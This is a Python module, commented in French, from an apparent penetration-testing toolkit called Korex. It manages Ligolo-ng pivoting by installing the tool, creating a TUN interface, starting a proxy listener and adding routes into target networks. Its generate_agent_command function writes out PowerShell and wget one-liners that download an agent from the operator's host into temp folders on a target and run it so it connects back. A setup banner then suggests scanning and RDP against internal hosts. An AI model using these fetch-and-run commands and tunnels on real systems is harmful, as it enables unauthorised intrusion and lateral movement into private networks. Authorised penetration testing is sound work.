#!/usr/bin/env python3
# Korex - Ligolo-ng Pivoting Manager
# Version avec import conditionnel de netifaces

import os
import sys
import json
import time
import socket
import subprocess
import threading
import shutil
from typing import Dict, List, Optional, Tuple, Any
from pathlib import Path

# Ajouter le chemin Korex
KOREX_PATH = "/usr/share/korex"
if os.path.exists(KOREX_PATH):
    sys.path.insert(0, KOREX_PATH)

try:
    from utils.ascii_art import print_success, print_error, print_info, print_warning
    from utils.helpers import get_timestamp, ensure_dir, random_string, validate_ip, validate_port
    from utils.subprocess_wrapper import safe_subprocess, run_in_background
except ImportError:
    # Fallback
    def print_success(msg): print(f"✅ {msg}")
    def print_error(msg): print(f"❌ {msg}")
    def print_info(msg): print(f"ℹ️ {msg}")
    def print_warning(msg): print(f"⚠️ {msg}")
    def get_timestamp(): 
        from datetime import datetime
        return datetime.now().strftime("%Y%m%d_%H%M%S")
    def ensure_dir(path): 
        os.makedirs(path, exist_ok=True)
        return path
    def random_string(l=8): 
        import random, string
        return ''.join(random.choices(string.ascii_letters + string.digits, k=l))
    def validate_ip(ip): return True
    def validate_port(p): return True

# Import conditionnel de netifaces
try:
    import netifaces
    NETIFACES_AVAILABLE = True
except ImportError:
    NETIFACES_AVAILABLE = False
    netifaces = None
    print_warning("Module 'netifaces' non installé. Vérification des interfaces limitée.")

class LigoloManager:
    """
    Gestionnaire de pivoting avec Ligolo-ng
    - Interface TUN pour routage
    - Proxy SOCKS5
    - Pivoting automatique
    """
    
    def __init__(self):
        """Initialise le gestionnaire Ligolo"""
        self.name = "Ligolo-ng"
        self.description = "Advanced pivoting toolkit"
        
        # Chemins
        self.install_path = "/opt/korex-tools/ligolo-ng"
        self.proxy_binary = f"{self.install_path}/proxy"
        self.agent_binary = f"{self.install_path}/agent"
        self.config_dir = "/etc/korex/ligolo"
        self.data_dir = "/usr/share/korex/data/ligolo"
        self.logs_dir = f"{self.data_dir}/logs"
        self.certs_dir = f"{self.data_dir}/certs"
        
        # État
        self.installed = self.check_installation()
        self.proxy_process = None
        self.proxy_running = False
        self.proxy_port = 11601
        self.agents = []
        self.routes = []
        self.tun_interface = "ligolo"
        
        # Statistiques
        self.stats = {
            "total_agents": 0,
            "active_agents": 0,
            "routes": 0,
            "data_transferred": 0
        }
        
        # Verrou pour thread-safety
        self.lock = threading.Lock()
        
        # Créer les répertoires
        ensure_dir(self.config_dir)
        ensure_dir(self.data_dir)
        ensure_dir(self.logs_dir)
        ensure_dir(self.certs_dir)
        
        # Vérifier l'installation
        if self.installed:
            print_success("Ligolo-ng trouvé")
        else:
            print_warning("Ligolo-ng non trouvé")
    
    def check_installation(self) -> bool:
        """
        Vérifie si Ligolo-ng est installé
        
        Returns:
            bool: True si installé
        """
        return (os.path.exists(self.proxy_binary) and 
                os.path.exists(self.agent_binary) and
                os.access(self.proxy_binary, os.X_OK))
    
    def install(self) -> bool:
        """
        Installe Ligolo-ng automatiquement
        
        Returns:
            bool: True si installation réussie
        """
        print_info("Installation de Ligolo-ng...")
        
        try:
            # Installer Go si nécessaire
            if not shutil.which("go"):
                print_info("Installation de Go...")
                subprocess.run("sudo apt install -y golang-go", shell=True)
            
            # Cloner le dépôt
            cmd = f"git clone https://github.com/tnpitsecurity/ligolo-ng.git {self.install_path}"
            subprocess.run(cmd, shell=True, check=True)
            
            # Compiler
            print_info("Compilation du proxy...")
            cmd = f"cd {self.install_path} && go build -o proxy cmd/proxy/main.go"
            subprocess.run(cmd, shell=True, check=True)
            
            print_info("Compilation de l'agent...")
            cmd = f"cd {self.install_path} && go build -o agent cmd/agent/main.go"
            subprocess.run(cmd, shell=True, check=True)
            
            self.installed = True
            print_success("Ligolo-ng installé avec succès")
            return True
            
        except Exception as e:
            print_error(f"Échec installation: {e}")
            return False
    
    def setup_tun_interface(self) -> bool:
        """
        Configure l'interface TUN
        
        Returns:
            bool: True si interface configurée
        """
        try:
            # Vérifier si l'interface existe déjà
            if NETIFACES_AVAILABLE:
                if self.tun_interface in netifaces.interfaces():
                    print_warning(f"Interface {self.tun_interface} existe déjà")
                    return True
            else:
                # Fallback: utiliser ip link show
                result = subprocess.run(
                    f"ip link show {self.tun_interface} 2>/dev/null",
                    shell=True,
                    capture_output=True
                )
                if result.returncode == 0:
                    print_warning(f"Interface {self.tun_interface} existe déjà")
                    return True
            
            # Créer l'interface TUN
            cmd = f"sudo ip tuntap add user {os.getenv('USER', 'root')} mode tun {self.tun_interface}"
            subprocess.run(cmd, shell=True, check=True)
            
            # Activer l'interface
            cmd = f"sudo ip link set {self.tun_interface} up"
            subprocess.run(cmd, shell=True, check=True)
            
            print_success(f"Interface TUN {self.tun_interface} créée")
            return True
            
        except Exception as e:
            print_error(f"Erreur configuration TUN: {e}")
            return False
    
    def cleanup_tun_interface(self) -> bool:
        """
        Nettoie l'interface TUN
        
        Returns:
            bool: True si nettoyage réussi
        """
        try:
            cmd = f"sudo ip link delete {self.tun_interface}"
            subprocess.run(cmd, shell=True, check=True)
            print_success(f"Interface {self.tun_interface} supprimée")
            return True
        except:
            return False
    
    def start_proxy(self,
                   port: int = 11601,
                   selfcert: bool = True,
                   verbose: bool = False) -> bool:
        """
        Démarre le proxy Ligolo
        
        Args:
            port: Port d'écoute
            selfcert: Utiliser un certificat auto-signé
            verbose: Mode verbeux
            
        Returns:
            bool: True si proxy démarré
        """
        if not self.installed:
            print_error("Ligolo-ng n'est pas installé")
            return False
        
        if self.proxy_running:
            print_warning("Proxy déjà en cours")
            return True
        
        print_info(f"Démarrage du proxy Ligolo sur le port {port}...")
        
        try:
            # Configurer l'interface TUN
            if not self.setup_tun_interface():
                return False
            
            # Construire la commande
            cmd = [self.proxy_binary]
            
            if selfcert:
                cmd.append("-selfcert")
            
            if verbose:
                cmd.append("-verbose")
            
            cmd.extend(["-laddr", f"0.0.0.0:{port}"])
            
            # Démarrer en arrière-plan
            log_file = f"{self.logs_dir}/proxy_{get_timestamp()}.log"
            with open(log_file, 'w') as f:
                self.proxy_process = subprocess.Popen(
                    cmd,
                    stdout=f,
                    stderr=subprocess.STDOUT
                )
            
            self.proxy_running = True
            self.proxy_port = port
            
            print_success(f"Proxy Ligolo démarré (PID: {self.proxy_process.pid})")
            print_info(f"Logs: {log_file}")
            
            # Attendre que le proxy soit prêt
            time.sleep(3)
            
            return True
            
        except Exception as e:
            print_error(f"Erreur démarrage proxy: {e}")
            return False
    
    def stop_proxy(self) -> bool:
        """
        Arrête le proxy Ligolo
        
        Returns:
            bool: True si proxy arrêté
        """
        if not self.proxy_running or not self.proxy_process:
            print_warning("Aucun proxy en cours")
            return True
        
        try:
            self.proxy_process.terminate()
            self.proxy_process.wait(timeout=5)
            
            with self.lock:
                self.proxy_running = False
                self.proxy_process = None
                self.agents.clear()
            
            # Nettoyer l'interface TUN
            self.cleanup_tun_interface()
            
            print_success("Proxy Ligolo arrêté")
            return True
            
        except subprocess.TimeoutExpired:
            self.proxy_process.kill()
            self.proxy_running = False
            print_warning("Proxy tué (timeout)")
            return True
        except Exception as e:
            print_error(f"Erreur arrêt proxy: {e}")
            return False
    
    def generate_agent(self,
                      os_type: str = "windows",
                      arch: str = "amd64",
                      output_file: Optional[str] = None) -> Optional[str]:
        """
        Génère un agent Ligolo
        
        Args:
            os_type: windows, linux
            arch: amd64, 386
            output_file: Fichier de sortie
            
        Returns:
            Optional[str]: Chemin de l'agent
        """
        if not output_file:
            timestamp = get_timestamp()
            ext = "exe" if os_type == "windows" else ""
            output_file = f"/tmp/ligolo_agent_{timestamp}.{ext}"
        
        try:
            # Copier l'agent approprié
            if os_type == "windows":
                src = f"{self.install_path}/agent.exe"
            else:
                src = self.agent_binary
            
            if os.path.exists(src):
                shutil.copy2(src, output_file)
                print_success(f"Agent généré: {output_file}")
                return output_file
            else:
                print_error(f"Agent source non trouvé: {src}")
                return None
                
        except Exception as e:
            print_error(f"Erreur génération agent: {e}")
            return None
    
    def generate_agent_command(self,
                              server_ip: str,
                              server_port: int = 11601,
                              ignore_cert: bool = True) -> str:
        """
        Génère la commande pour lancer l'agent sur la cible
        
        Args:
            server_ip: IP du serveur proxy
            server_port: Port du serveur
            ignore_cert: Ignorer les erreurs de certificat
            
        Returns:
            str: Commande à exécuter
        """
        cert_flag = "-ignore-cert" if ignore_cert else ""
        
        windows_cmd = (
            f"powershell -Command \""
            f"Invoke-WebRequest -Uri http://{server_ip}:8000/agent.exe -OutFile C:\\Windows\\Temp\\agent.exe; "
            f"C:\\Windows\\Temp\\agent.exe -connect {server_ip}:{server_port} {cert_flag}\""
        )
        
        linux_cmd = (
            f"wget -O /tmp/agent http://{server_ip}:8000/agent && "
            f"chmod +x /tmp/agent && "
            f"/tmp/agent -connect {server_ip}:{server_port} {cert_flag}"
        )
        
        return f"""
# Windows:
{windows_cmd}

# Linux:
{linux_cmd}
"""
    
    def add_route(self, subnet: str) -> bool:
        """
        Ajoute une route vers un réseau via Ligolo
        
        Args:
            subnet: Sous-réseau (ex: 192.168.1.0/24)
            
        Returns:
            bool: True si route ajoutée
        """
        if not self.proxy_running:
            print_error("Proxy non démarré")
            return False
        
        try:
            # Commande pour ajouter la route via Ligolo
            cmd = f"sudo ip route add {subnet} dev {self.tun_interface}"
            subprocess.run(cmd, shell=True, check=True)
            
            with self.lock:
                self.routes.append({
                    'subnet': subnet,
                    'added': get_timestamp(),
                    'active': True
                })
                self.stats["routes"] = len(self.routes)
            
            print_success(f"Route {subnet} ajoutée via {self.tun_interface}")
            return True
            
        except Exception as e:
            print_error(f"Erreur ajout route: {e}")
            return False
    
    def remove_route(self, subnet: str) -> bool:
        """
        Supprime une route
        
        Args:
            subnet: Sous-réseau à supprimer
            
        Returns:
            bool: True si route supprimée
        """
        try:
            cmd = f"sudo ip route del {subnet}"
            subprocess.run(cmd, shell=True, check=True)
            
            with self.lock:
                self.routes = [r for r in self.routes if r['subnet'] != subnet]
                self.stats["routes"] = len(self.routes)
            
            print_success(f"Route {subnet} supprimée")
            return True
            
        except Exception as e:
            print_error(f"Erreur suppression route: {e}")
            return False
    
    def list_agents(self) -> List[Dict]:
        """Liste les agents connectés"""
        # Cette fonction nécessiterait une API avec Ligolo
        # Pour l'instant, on retourne une liste vide
        return self.agents
    
    def list_routes(self) -> List[Dict]:
        """Liste les routes actives"""
        return self.routes
    
    def setup_pivoting(self,
                      server_ip: str = "0.0.0.0",
                      server_port: int = 11601,
                      subnets: Optional[List[str]] = None) -> bool:
        """
        Configure un environnement de pivoting complet
        
        Args:
            server_ip: IP du serveur
            server_port: Port du serveur
            subnets: Liste des sous-réseaux à router
            
        Returns:
            bool: True si configuration réussie
        """
        # Démarrer le proxy
        if not self.start_proxy(server_port):
            return False
        
        # Ajouter les routes
        if subnets:
            for subnet in subnets:
                self.add_route(subnet)
        
        print_info(f"""
╔═══════════════════════════════════════════════════════════╗
║               PIVOTING LIGOLO CONFIGURÉ                   ║
╠═══════════════════════════════════════════════════════════╣
║                                                           ║
║  Proxy: {server_ip}:{server_port}                         ║
║  Interface TUN: {self.tun_interface}                      ║
║                                                           ║
║  Commande agent à exécuter sur la cible:                  ║
║  ─────────────────────────────────────────────────────    ║
║  agent -connect {server_ip}:{server_port} -ignore-cert    ║
║                                                           ║
║  Routes ajoutées: {len(self.routes)}                      ║
║                                                           ║
║  Pour accéder aux réseaux internes:                       ║
║  • ping 192.168.1.1                                       ║
║  • nmap -sV 192.168.1.0/24                                ║
║  • rdesktop 192.168.1.100                                 ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝
        """)
        
        return True
    
    def get_stats(self) -> Dict:
        """Retourne les statistiques"""
        return {
            **self.stats,
            "proxy_running": self.proxy_running,
            "proxy_port": self.proxy_port,
            "agents_count": len(self.agents),
            "routes_count": len(self.routes),
            "netifaces_available": NETIFACES_AVAILABLE
        }
    
    def display_menu(self):
        """Affiche le menu interactif"""
        print_info("""
╔═══════════════════════════════════════════════╗
║              LIGOLO-NG MANAGER                ║
╠═══════════════════════════════════════════════╣
║                                               ║
║  [1] Démarrer le proxy                        ║
║  [2] Arrêter le proxy                         ║
║  [3] Configurer le pivoting                   ║
║  [4] Générer un agent                         ║
║  [5] Générer commande agent                   ║
║  [6] Ajouter une route                        ║
║  [7] Supprimer une route                      ║
║  [8] Lister les routes                        ║
║  [9] Statistiques                             ║
║  [10] Installer Ligolo-ng                     ║
║  [0] Quitter                                  ║
║                                               ║
╚═══════════════════════════════════════════════╝
        """)
        
        choice = input("Choix: ").strip()
        
        if choice == "1":
            port = int(input("Port [11601]: ").strip() or "11601")
            self.start_proxy(port)
        
        elif choice == "2":
            self.stop_proxy()
        
        elif choice == "3":
            port = int(input("Port [11601]: ").strip() or "11601")
            subnets = input("Sous-réseaux (séparés par des virgules): ").strip()
            subnet_list = [s.strip() for s in subnets.split(',')] if subnets else None
            self.setup_pivoting(server_port=port, subnets=subnet_list)
        
        elif choice == "4":
            os_type = input("OS (windows/linux) [windows]: ").strip() or "windows"
            self.generate_agent(os_type)
        
        elif choice == "5":
            server_ip = input("IP du serveur: ").strip()
            server_port = int(input("Port [11601]: ").strip() or "11601")
            print(self.generate_agent_command(server_ip, server_port))
        
        elif choice == "6":
            subnet = input("Sous-réseau (ex: 192.168.1.0/24): ").strip()
            self.add_route(subnet)
        
        elif choice == "7":
            subnet = input("Sous-réseau à supprimer: ").strip()
            self.remove_route(subnet)
        
        elif choice == "8":
            routes = self.list_routes()
            print_info(f"\nRoutes actives: {len(routes)}")
            for r in routes:
                print(f"  • {r['subnet']}")
        
        elif choice == "9":
            stats = self.get_stats()
            print_info("\nStatistiques:")
            for key, value in stats.items():
                print(f"  {key}: {value}")
        
        elif choice == "10" and not self.installed:
            self.install()


# Point d'entrée pour test
if __name__ == "__main__":
    ligolo = LigoloManager()
    ligolo.display_menu()